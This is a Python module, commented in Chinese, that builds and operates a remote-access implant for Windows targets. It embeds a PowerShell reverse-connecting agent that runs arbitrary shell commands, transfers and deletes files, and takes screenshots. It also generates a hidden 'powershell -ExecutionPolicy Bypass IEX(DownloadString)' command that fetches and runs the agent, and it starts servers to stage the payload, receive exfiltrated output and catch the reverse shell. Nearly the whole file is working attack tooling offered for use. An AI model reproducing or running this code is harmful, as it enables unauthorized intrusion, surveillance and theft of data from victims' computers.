# -*- coding: utf-8 -*-
"""SYSTEM Agent：脚本投放、反连监听、远程会话客户端。

分层：本模块只管“Agent 通道”本身（PowerShell 脚本、三个服务端、行协议客户端、
端口与远端路径工具），不依赖 9030 报文与 tkinter；投放所用的 UDP 报文由
services/mmpc9030.py 负责，GUI/CLI 只做编排。
"""
from __future__ import annotations

import base64
import os
import socket
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from . import agent_py

CHUNK = 49152
UP_CHUNK = 3072

# --------------------------------------------------------------------------
# 目标端 PowerShell 脚本（脚本一次下发，行协议常驻）
# --------------------------------------------------------------------------
AGENT_PS = r"""$ErrorActionPreference = 'SilentlyContinue'
$srv = '%(srv)s'
$port = %(port)d
$client = New-Object Net.Sockets.TcpClient
try { $client.Connect($srv, $port) } catch { exit 1 }
$stream = $client.GetStream()
$reader = New-Object IO.StreamReader($stream, [Text.Encoding]::ASCII)
$writer = New-Object IO.StreamWriter($stream, [Text.Encoding]::ASCII)
$writer.AutoFlush = $true

function B64S([string]$s) { [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($s)) }
function B64D([string]$s) { [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($s)) }
function Send([string]$line) { $writer.WriteLine($line) }
function SendBlob([string]$tag, [byte[]]$bytes) {
    $b = [Convert]::ToBase64String($bytes)
    Send ($tag + 'B ' + $b.Length)
    $i = 0
    while ($i -lt $b.Length) {
        $n = [Math]::Min(4096, $b.Length - $i)
        Send $b.Substring($i, $n)
        $i += $n
    }
    Send ($tag + 'E')
}

$sid = (Get-Process -Id $PID).SessionId
$hostname = $env:COMPUTERNAME
Send ('HELLO ' + (whoami) + '|' + $sid + '|' + $hostname)

while ($true) {
    $line = $reader.ReadLine()
    if ($line -eq $null) { break }
    if ($line.Trim() -eq '') { continue }
    $sp = $line.Split(' ')
    $c = $sp[0]
    if ($c -eq 'PING') {
        Send ('PONG ' + (Get-Date -Format 'o'))
    } elseif ($c -eq 'INFO') {
        $os = (Get-CimInstance Win32_OperatingSystem).Caption
        Send ('INFO ' + (B64S ((whoami) + '|' + $sid + '|' + $hostname + '|' + $os)))
    } elseif ($c -eq 'PWD') {
        Send ('PWD ' + (B64S ((Get-Location).Path)))
    } elseif ($c -eq 'STAT') {
        $path = B64D($sp[1])
        try {
            if (Test-Path -LiteralPath $path) {
                $it = Get-Item -LiteralPath $path -Force
                $t = 'F'; if ($it.PSIsContainer) { $t = 'D' }
                $ticks = 0
                try { $ticks = $it.LastWriteTimeUtc.Ticks } catch { }
                $len = 0
                try { $len = $it.Length } catch { }
                if ($len -eq $null) { $len = 0 }
                Send ('STAT ' + (B64S ($it.FullName)) + '|' + $len + '|' + $ticks + '|' + $t)
            } else {
                Send 'ERR ' + (B64S ('not found: ' + $path))
            }
        } catch {
            Send 'ERR ' + (B64S $_.Exception.Message)
        }
    } elseif ($c -eq 'LS') {
        $path = B64D($sp[1])
        if (-not (Test-Path -LiteralPath $path)) {
            Send 'ERR ' + (B64S ('not found: ' + $path))
        } else {
            $items = @(Get-ChildItem -LiteralPath $path -Force -ErrorAction SilentlyContinue)
            Send ('LSB ' + $items.Count)
            foreach ($it in $items) {
                $t = 'F'; if ($it.PSIsContainer) { $t = 'D' }
                $ticks = 0
                try { $ticks = $it.LastWriteTimeUtc.Ticks } catch { }
                $len = 0
                try { $len = $it.Length } catch { }
                if ($len -eq $null) { $len = 0 }
                Send ('E ' + (B64S ($it.Name)) + '|' + $len + '|' + $ticks + '|' + $t)
            }
            Send 'LSE'
        }
    } elseif ($c -eq 'GETB') {
        $path = B64D($sp[1]); $off = [int64]$sp[2]; $len = [int]$sp[3]
        try {
            $fs = [IO.File]::Open($path, 'Open', 'Read', 'ReadWrite')
            $fs.Seek($off, 'Begin') | Out-Null
            $buf = New-Object byte[] $len
            $n = $fs.Read($buf, 0, $len)
            $fs.Close()
            $out = New-Object byte[] $n
            [Array]::Copy($buf, $out, $n)
            SendBlob 'DB' $out
        } catch {
            Send 'ERR ' + (B64S ($_.Exception.Message))
        }
    } elseif ($c -eq 'PUTB') {
        $path = B64D($sp[1]); $total = [int64]$sp[2]
        try {
            $fs = [IO.File]::Create($path)
            Send 'READY'
            $got = 0
            while ($true) {
                $l = $reader.ReadLine()
                if ($l -eq 'DONE' -or $l -eq $null) { break }
                try {
                    $buf = [Convert]::FromBase64String($l)
                    $fs.Write($buf, 0, $buf.Length)
                    $got += $buf.Length
                } catch { }
            }
            $fs.Close()
            Send ('PUTOK ' + $got)
        } catch {
            Send 'ERR ' + (B64S ($_.Exception.Message))
        }
    } elseif ($c -eq 'SHOT') {
        try {
            Add-Type -AssemblyName System.Windows.Forms
            Add-Type -AssemblyName System.Drawing
            $r = [Windows.Forms.SystemInformation]::VirtualScreen
            $bmp = New-Object System.Drawing.Bitmap $r.Width, $r.Height
            $g = [System.Drawing.Graphics]::FromImage($bmp)
            $g.CopyFromScreen($r.Left, $r.Top, 0, 0, $bmp.Size)
            $ms = New-Object IO.MemoryStream
            $bmp.Save($ms, [System.Drawing.Imaging.ImageFormat]::Png)
            SendBlob 'SHOT' $ms.ToArray()
            $g.Dispose(); $bmp.Dispose(); $ms.Dispose()
        } catch {
            $m = $_.Exception.Message
            if (-not $m) { $m = $_.Exception.GetType().FullName }
            Send 'ERR ' + (B64S ('shot failed: ' + $m))
        }
    } elseif ($c -eq 'EXEC') {
        $cmd = B64D($sp[1])
        try {
            $out = (& cmd.exe /c $cmd 2>&1 | Out-String)
        } catch {
            $out = $_.Exception.Message
        }
        SendBlob 'XB' ([Text.Encoding]::UTF8.GetBytes($out))
    } elseif ($c -eq 'MKDIR') {
        try { New-Item -ItemType Directory -Path (B64D($sp[1])) -Force | Out-Null; Send 'OK' }
        catch { Send 'ERR ' + (B64S $_.Exception.Message) }
    } elseif ($c -eq 'RM') {
        try { Remove-Item -LiteralPath (B64D($sp[1])) -Recurse -Force; Send 'OK' }
        catch { Send 'ERR ' + (B64S $_.Exception.Message) }
    } elseif ($c -eq 'REN') {
        try { Move-Item -LiteralPath (B64D($sp[1])) -Destination (B64D($sp[2])) -Force; Send 'OK' }
        catch { Send 'ERR ' + (B64S $_.Exception.Message) }
    } elseif ($c -eq 'CP') {
        try { Copy-Item -LiteralPath (B64D($sp[1])) -Destination (B64D($sp[2])) -Recurse -Force; Send 'OK' }
        catch { Send 'ERR ' + (B64S $_.Exception.Message) }
    } elseif ($c -eq 'BYE') {
        break
    }
}
$client.Close()
"""


def build_agent_script(srv, port):
    """生成目标端脚本：$srv 为回连地址，$port 为反连端口。"""
    return (AGENT_PS % {"srv": srv, "port": int(port)}).encode("utf-8")


def build_agent_cmd3(http_host, http_port, path="/agent.ps1"):
    """构造下发命令（cmd3 字段）：从本机 HTTP 拉脚本并就地执行。"""
    url = "http://%s:%d%s" % (http_host, int(http_port), path)
    return ("powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass "
            "-Command \"IEX((New-Object Net.WebClient).DownloadString('%s'))\"" % url)


# --------------------------------------------------------------------------
# 端口与远端路径工具
# --------------------------------------------------------------------------
def free_port(prefer=0, bind="0.0.0.0", span=64):
    """从 prefer 起找一个能 bind 的端口；prefer=0 时由系统分配。"""
    candidates = [prefer] if not prefer else list(range(int(prefer), int(prefer) + span))
    for port in candidates:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind((bind, int(port)))
            return s.getsockname()[1]
        except OSError:
            continue
        finally:
            s.close()
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.bind((bind, 0))
        return s.getsockname()[1]
    finally:
        s.close()


def pick_ports(prefer_http=8080, prefer_rev=4444, bind="0.0.0.0"):
    """一次挑齐三处端口：脚本 HTTP、回传 HTTP（http+1 起）、反连 TCP。"""
    http = free_port(prefer_http, bind)
    exfil = free_port(http + 1 if prefer_http else 0, bind)
    if exfil == http:
        exfil = free_port(http + 1, bind)
    rev = free_port(prefer_rev, bind)
    return {"http": http, "exfil": exfil, "rev": rev}


def split_path(path):
    """拆分 Windows 远端路径为 (目录, 名字)。"""
    p = (path or "").replace("/", "\\").rstrip("\\")
    if not p:
        return "\\", ""
    idx = p.rfind("\\")
    if idx <= 1:
        return p[:idx + 1] or "\\", p[idx + 1:]
    return p[:idx], p[idx + 1:]


def remote_parent(path):
    """上一级目录；已在盘根时返回自身（C:\\ → C:\\）。"""
    p = (path or "").replace("/", "\\").rstrip("\\")
    if not p:
        return "\\"
    if len(p) == 2 and p[1] == ":":
        return p + "\\"
    if len(p) <= 3:
        return p
    head, _name = split_path(p)
    if head and len(head) == 2 and head[1] == ":":
        return head + "\\"
    return head or "\\"


def remote_join(dirpath, name):
    """拼接远端路径（name 为绝对路径时直接返回 name）。"""
    name = (name or "").replace("/", "\\")
    if len(name) > 1 and name[1] == ":":
        return name
    base = (dirpath or "").replace("/", "\\").rstrip("\\")
    if not base:
        return name
    return base + "\\" + name


def natural_size(n):
    try:
        n = int(n)
    except (TypeError, ValueError):
        return "-"
    if n < 1024:
        return "%d B" % n
    for unit in ("KB", "MB", "GB", "TB"):
        n /= 1024.0
        if n < 1024:
            return "%.1f %s" % (n, unit)
    return "%.1f PB" % n


def ticks_to_str(ticks):
    try:
        t = int(ticks)
        if t <= 0:
            return "-"
        return time.strftime("%Y-%m-%d %H:%M:%S",
                             time.localtime(t / 10000000.0 - 11644473600))
    except Exception:
        return "-"


# --------------------------------------------------------------------------
# 服务端：脚本分发 + 输出回传 + 反连监听
# --------------------------------------------------------------------------
class _ScriptHandler(BaseHTTPRequestHandler):
    script = b""
    path_prefix = "/agent.ps1"

    def do_GET(self):  # noqa: N802
        if self.path.startswith(self.path_prefix):
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Length", str(len(self.script)))
            self.end_headers()
            self.wfile.write(self.script)
        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, fmt, *a):
        pass


class ScriptServer(object):
    """把 Agent 脚本通过 HTTP 暴露给目标机（端口冲突时抛 OSError）。"""

    def __init__(self, host, port, script, path="/agent.ps1"):
        self._script = script
        self._path = path or "/agent.ps1"
        self.httpd = ThreadingHTTPServer((host, int(port)), self._bind_handler())
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)

    def _bind_handler(self):
        script, prefix = self._script, self._path

        class _H(_ScriptHandler):
            pass

        _H.script = script
        _H.path_prefix = prefix
        return _H

    @property
    def port(self):
        return self.httpd.server_address[1]

    def start(self):
        self.thread.start()
        return self

    def stop(self):
        try:
            self.httpd.shutdown()
            self.httpd.server_close()
        except Exception:
            pass


class _ExfilHandler(BaseHTTPRequestHandler):
    def _ok(self, body=b"ok"):
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):  # noqa: N802
        try:
            n = int(self.headers.get("Content-Length", "0") or 0)
        except ValueError:
            n = 0
        body = self.rfile.read(n) if n > 0 else b""
        cb = getattr(self.server, "on_record", None)
        if cb:
            try:
                cb(self.path, self.client_address, body.decode("utf-8", "replace"))
            except Exception:
                pass
        self._ok()

    def do_GET(self):  # noqa: N802
        self._ok()

    def log_message(self, fmt, *a):
        pass


class ExfilServer(object):
    """接收目标机 curl 回传的命令输出。"""

    def __init__(self, host="0.0.0.0", port=8080, on_record=None):
        self.httpd = ThreadingHTTPServer((host, int(port)), _ExfilHandler)
        self.httpd.on_record = on_record
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)

    @property
    def port(self):
        return self.httpd.server_address[1]

    def start(self):
        self.thread.start()
        return self

    def stop(self):
        try:
            self.httpd.shutdown()
            self.httpd.server_close()
        except Exception:
            pass


class AgentListener(object):
    """监听 Agent 反连；accept 后回调 on_agent(Agent)。可多次 accept 吗？只取第一个。"""

    def __init__(self, bind="0.0.0.0", port=4444, on_agent=None, on_log=None,
                 accept_timeout=120):
        self.bind = bind
        self.port = int(port)
        self.on_agent = on_agent or (lambda agent: None)
        self.on_log = on_log or (lambda text, tag="info": None)
        self.accept_timeout = float(accept_timeout)
        self._srv = None
        self._accepted = threading.Event()
        self._stop = threading.Event()
        self.agent = None
        self.peer = None
        self.error = None

    def start(self):
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((self.bind, self.port))
        srv.listen(2)
        srv.settimeout(0.5)
        self.port = srv.getsockname()[1]
        self._srv = srv
        threading.Thread(target=self._accept, name="agent-accept", daemon=True).start()
        return self

    def _accept(self):
        deadline = time.time() + self.accept_timeout
        while time.time() < deadline and not self._stop.is_set():
            try:
                conn, peer = self._srv.accept()
            except socket.timeout:
                continue
            except OSError as exc:
                self.error = str(exc)
                return
            greeting = b""
            try:
                conn.settimeout(5.0)
                greeting = conn.recv(4096)
            except OSError:
                pass
            self.agent = Agent(conn)
            self.agent.greeting = greeting.decode("utf-8", "replace").strip()
            self.peer = peer
            self._accepted.set()
            self.on_log("Agent 已连入 %s:%d  %s"
                        % (peer[0], peer[1], self.agent.greeting), "done")
            self.on_agent(self.agent)
            return
        if not self._stop.is_set():
            self.error = "等待反连超时（%.0fs）" % self.accept_timeout

    def wait(self, timeout=None):
        return self._accepted.wait(self.accept_timeout if timeout is None else timeout)

    def stop(self):
        self._stop.set()
        if self._srv is not None:
            try:
                self._srv.close()
            except OSError:
                pass


# --------------------------------------------------------------------------
# 客户端：行协议（HELLO/INFO/PWD/STAT/LS/GETB/PUTB/SHOT/EXEC/*/BYE）
# --------------------------------------------------------------------------
class AgentError(IOError):
    """Agent 侧返回的错误（远端语义），与本地 IO 错误区分开。"""


class Agent(object):
    def __init__(self, sock, timeout=30.0):
        self.sock = sock
        self.sock.settimeout(timeout)
        self.reader = sock.makefile("rb")
        self.lock = threading.RLock()
        self.greeting = ""
        self.peer = None
        self.alive = True
        self.last_ping = 0.0
        self.stat_supported = True

    # ---- 基础 IO -----------------------------------------------------
    def close(self):
        self.alive = False
        try:
            self.reader.close()
        except Exception:
            pass
        try:
            self.sock.close()
        except Exception:
            pass

    def _send(self, text):
        if not self.alive:
            raise AgentError("agent 已断开")
        self.sock.sendall((text + "\n").encode("ascii"))

    def _line(self):
        data = self.reader.readline()
        if not data:
            self.alive = False
            raise AgentError("agent 已断开")
        return data.decode("utf-8", "replace").rstrip("\r\n")

    def _blob(self, tag, head=None):
        if head is None:
            head = self._line()
        if head.startswith("ERR "):
            raise AgentError(base64.b64decode(head[4:]).decode("utf-8", "replace"))
        parts = head.split(" ")
        if len(parts) < 2 or parts[0] != tag + "B":
            raise AgentError("非预期应答: %r" % head)
        total = int(parts[1])
        buf, got = [], 0
        while got < total:
            chunk = self._line()
            buf.append(chunk)
            got += len(chunk)
        end = self._line()
        if end != tag + "E":
            raise AgentError("blob 结束标记异常: %r" % end)
        return base64.b64decode("".join(buf)[:total])

    @staticmethod
    def _err(line):
        if line.startswith("ERR "):
            raise AgentError(base64.b64decode(line[4:]).decode("utf-8", "replace"))
        return line

    # ---- 会话状态 -----------------------------------------------------
    def ping(self, timeout=5.0):
        """心跳探测；失败即标记断开并返回 False。"""
        old = self.sock.gettimeout()
        try:
            self.sock.settimeout(timeout)
            with self.lock:
                self._send("PING")
                line = self._line()
            ok = line.startswith("PONG")
            if ok:
                self.last_ping = time.time()
            return ok
        except Exception:
            self.alive = False
            return False
        finally:
            try:
                self.sock.settimeout(old)
            except Exception:
                pass

    # ---- 信息 ---------------------------------------------------------
    def info(self):
        with self.lock:
            self._send("INFO")
            line = self._err(self._line())
        if not line.startswith("INFO "):
            raise AgentError("INFO 失败: %r" % line)
        return base64.b64decode(line[5:]).decode("utf-8", "replace").split("|")

    def pwd(self):
        with self.lock:
            self._send("PWD")
            line = self._err(self._line())
        if not line.startswith("PWD "):
            raise AgentError("PWD 失败: %r" % line)
        return base64.b64decode(line[4:]).decode("utf-8", "replace")

    def stat(self, path):
        """远端 stat：{'path','size','ticks','dir'}。

        老版本 Agent 没有 STAT 命令时自动回退到父目录 LS 查找同名项。"""
        if self.stat_supported:
            with self.lock:
                self._send("STAT " + self._b64(path))
                line = self._line()
            if line.startswith("STAT "):
                full, size, ticks, typ = line[5:].split("|")
                return {"path": base64.b64decode(full).decode("utf-8", "replace"),
                        "size": int(size or 0), "ticks": int(ticks or 0),
                        "dir": typ == "D"}
            if line.startswith("ERR "):
                raise AgentError(base64.b64decode(line[4:]).decode("utf-8", "replace"))
            # 未知命令（老脚本）：静默降级
            self.stat_supported = False
        parent, name = split_path(path)
        for entry in self.ls(parent or "\\"):
            if entry["name"].lower() == (name or "").lower():
                return {"path": remote_join(parent, entry["name"]),
                        "size": entry["size"], "ticks": entry["ticks"],
                        "dir": entry["dir"]}
        raise AgentError("not found: %s" % path)

    def size_of(self, path):
        return self.stat(path)["size"]

    def ls(self, path):
        with self.lock:
            self._send("LS " + self._b64(path))
            line = self._line()
            if line.startswith("ERR "):
                raise AgentError(base64.b64decode(line[4:]).decode("utf-8", "replace"))
            if not line.startswith("LSB "):
                raise AgentError("LS 失败: %r" % line)
            count = int(line.split(" ", 1)[1])
            entries = []
            for _ in range(count):
                row = self._line()
                if not row.startswith("E "):
                    raise AgentError("LS 行异常: %r" % row)
                name_b64, size, ticks, typ = row[2:].split("|")
                entries.append({"name": base64.b64decode(name_b64).decode("utf-8", "replace"),
                                "size": int(size or 0), "ticks": int(ticks or 0),
                                "dir": typ == "D"})
            end = self._line()
            if end != "LSE":
                raise AgentError("LS 结束异常: %r" % end)
        entries.sort(key=lambda e: (not e["dir"], e["name"].lower()))
        return entries

    # ---- 传输 ---------------------------------------------------------
    def get_chunk(self, path, offset, length):
        with self.lock:
            self._send("GETB %s %d %d" % (self._b64(path), offset, length))
            return self._blob("DB", self._line())

    def download(self, remote_path, local_path, size=None, progress=None,
                 cancel=None):
        """下载远端文件；size=None 时自动 stat（不再要求用户手填）。"""
        if size is None:
            size = self.size_of(remote_path)
        done = 0
        parent = os.path.dirname(os.path.abspath(local_path))
        if parent and not os.path.isdir(parent):
            os.makedirs(parent, exist_ok=True)
        with open(local_path, "wb") as fh:
            while done < size:
                if cancel is not None and cancel.is_set():
                    raise AgentError("已取消")
                want = min(CHUNK, size - done)
                data = self.get_chunk(remote_path, done, want)
                if not data:
                    break
                fh.write(data)
                done += len(data)
                if progress:
                    progress(done, size)
        return done

    def put_file(self, local_path, remote_path, progress=None, cancel=None):
        size = os.path.getsize(local_path)
        with self.lock:
            self._send("PUTB %s %d" % (self._b64(remote_path), size))
            line = self._line()
            if line != "READY":
                raise AgentError(base64.b64decode(line[4:]).decode("utf-8", "replace")
                                 if line.startswith("ERR ") else "PUTB 未就绪: %r" % line)
            sent = 0
            with open(local_path, "rb") as fh:
                while True:
                    if cancel is not None and cancel.is_set():
                        self._send("DONE")
                        self._line()
                        raise AgentError("已取消")
                    chunk = fh.read(UP_CHUNK)
                    if not chunk:
                        break
                    self._send(base64.b64encode(chunk).decode("ascii"))
                    sent += len(chunk)
                    if progress:
                        progress(sent, size)
            self._send("DONE")
            line = self._line()
        if not line.startswith("PUTOK "):
            raise AgentError("上传失败: %r" % line)
        return int(line.split(" ", 1)[1])

    # ---- 其它 ---------------------------------------------------------
    def shot(self):
        with self.lock:
            self._send("SHOT")
            line = self._line()
            if line.startswith("ERR "):
                raise AgentError(base64.b64decode(line[4:]).decode("utf-8", "replace"))
            head = line.split(" ")
            if len(head) != 2 or head[0] != "SHOTB":
                raise AgentError("SHOT 异常: %r" % line)
            total = int(head[1])
            buf, got = [], 0
            while got < total:
                chunk = self._line()
                buf.append(chunk)
                got += len(chunk)
            end = self._line()
        if end != "SHOTE":
            raise AgentError("SHOT 结束异常: %r" % end)
        return base64.b64decode("".join(buf)[:total])

    def exec_cmd(self, cmd):
        with self.lock:
            self._send("EXEC " + self._b64(cmd))
            return self._blob("XB").decode("utf-8", "replace")

    def op(self, name, *paths):
        args = " ".join(self._b64(p) for p in paths)
        with self.lock:
            self._send(name + (" " + args if args else ""))
            line = self._line()
        if line.startswith("ERR "):
            raise AgentError(base64.b64decode(line[4:]).decode("utf-8", "replace"))
        return line

    def bye(self):
        try:
            with self.lock:
                self._send("BYE")
        except Exception:
            pass

    @staticmethod
    def _b64(text):
        return base64.b64encode(text.encode("utf-8")).decode("ascii")


# --------------------------------------------------------------------------
# 会话：一次投放的完整生命周期（脚本服务 + 回传服务 + 反连监听）
# --------------------------------------------------------------------------
SESSION_IDLE = "idle"
SESSION_WAITING = "waiting"
SESSION_ONLINE = "online"
SESSION_CLOSED = "closed"


class AgentSession(object):
    """管理一次投放用到的三个服务端与连接状态，避免重复点击泄漏端口。"""

    def __init__(self, bind="0.0.0.0", http_port=0, rev_port=0, exfil_port=0,
                 accept_timeout=120, on_log=None, on_agent=None,
                 mode="powershell", interp="auto"):
        self.bind = bind
        self.mode = mode if mode in ("powershell", "python") else "powershell"
        self.interp = interp or "auto"
        self.script_path = "/agent.ps1"
        self.want_http = int(http_port or 0)
        self.want_rev = int(rev_port or 0)
        self.want_exfil = int(exfil_port or 0)
        self.accept_timeout = accept_timeout
        self.on_log = on_log or (lambda text, tag="info": None)
        self.on_agent = on_agent or (lambda agent: None)
        self.script_srv = None
        self.exfil_srv = None
        self.listener = None
        self.agent = None
        self.state = SESSION_IDLE
        self.http_port = 0
        self.exfil_port = 0
        self.rev_port = 0
        self.error = None

    @property
    def running(self):
        return self.listener is not None and self.state in (SESSION_WAITING, SESSION_ONLINE)

    def start(self, srv_ip, rev_port=None):
        """启动三个服务端；端口 0 表示自动挑选。返回实际端口。"""
        self.stop()
        self.state = SESSION_WAITING
        self.error = None
        rev = int(rev_port or self.want_rev or 0)
        if not self.want_http:
            ports = pick_ports(8080, rev or 4444, self.bind)
            http_port, exfil_port, rev = ports["http"], ports["exfil"], ports["rev"]
            if exfil_port == http_port:
                exfil_port = free_port(http_port + 1, self.bind)
        else:
            http_port = free_port(self.want_http, self.bind, span=1)
            exfil_port = free_port(self.want_exfil or http_port + 1, self.bind)
            rev = free_port(rev or 4444, self.bind, span=1)
        if self.mode == "python":
            script = agent_py.build_py_script(srv_ip, rev)
            self.script_path = "/agent.py"
        else:
            script = build_agent_script(srv_ip, rev)
            self.script_path = "/agent.ps1"
        try:
            self.script_srv = ScriptServer(self.bind, http_port, script,
                                           self.script_path).start()
            self.http_port = self.script_srv.port
        except OSError as exc:
            self.error = "脚本 HTTP 端口 %d 不可用: %s" % (http_port, exc)
            self.state = SESSION_CLOSED
            raise AgentError(self.error)
        try:
            self.exfil_srv = ExfilServer(self.bind, exfil_port).start()
            self.exfil_port = self.exfil_srv.port
        except OSError as exc:
            self.stop()
            self.error = "回传 HTTP 端口 %d 不可用: %s" % (exfil_port, exc)
            raise AgentError(self.error)
        try:
            self.listener = AgentListener(self.bind, rev,
                                          on_agent=self._on_agent,
                                          on_log=self.on_log,
                                          accept_timeout=self.accept_timeout).start()
            self.rev_port = self.listener.port
        except OSError as exc:
            self.stop()
            self.error = "反连端口 %d 不可用: %s" % (rev, exc)
            raise AgentError(self.error)
        self.on_log("服务就绪：脚本 HTTP %d / 回传 %d / 反连 %d"
                    % (self.http_port, self.exfil_port, self.rev_port), "info")
        return {"http": self.http_port, "exfil": self.exfil_port, "rev": self.rev_port}

    def cmd3(self, srv_ip):
        """按当前模式生成在目标机拉起 Agent 的命令行。"""
        if self.mode == "python":
            return agent_py.build_py_cmd3(srv_ip, self.http_port, self.interp,
                                          self.script_path)
        return build_agent_cmd3(srv_ip, self.http_port, self.script_path)

    def _on_agent(self, agent):
        self.agent = agent
        self.state = SESSION_ONLINE
        self.on_agent(agent)

    def wait(self, timeout=None):
        if self.listener is None:
            return False
        ok = self.listener.wait(timeout)
        if not ok:
            self.error = self.listener.error or "等待反连超时"
        return ok

    def stop(self, close_agent=True):
        if close_agent and self.agent is not None:
            try:
                self.agent.bye()
                self.agent.close()
            except Exception:
                pass
        self.agent = None
        for srv in (self.listener, self.exfil_srv, self.script_srv):
            if srv is not None:
                try:
                    srv.stop()
                except Exception:
                    pass
        self.listener = None
        self.exfil_srv = None
        self.script_srv = None
        if self.state != SESSION_CLOSED:
            self.state = SESSION_CLOSED
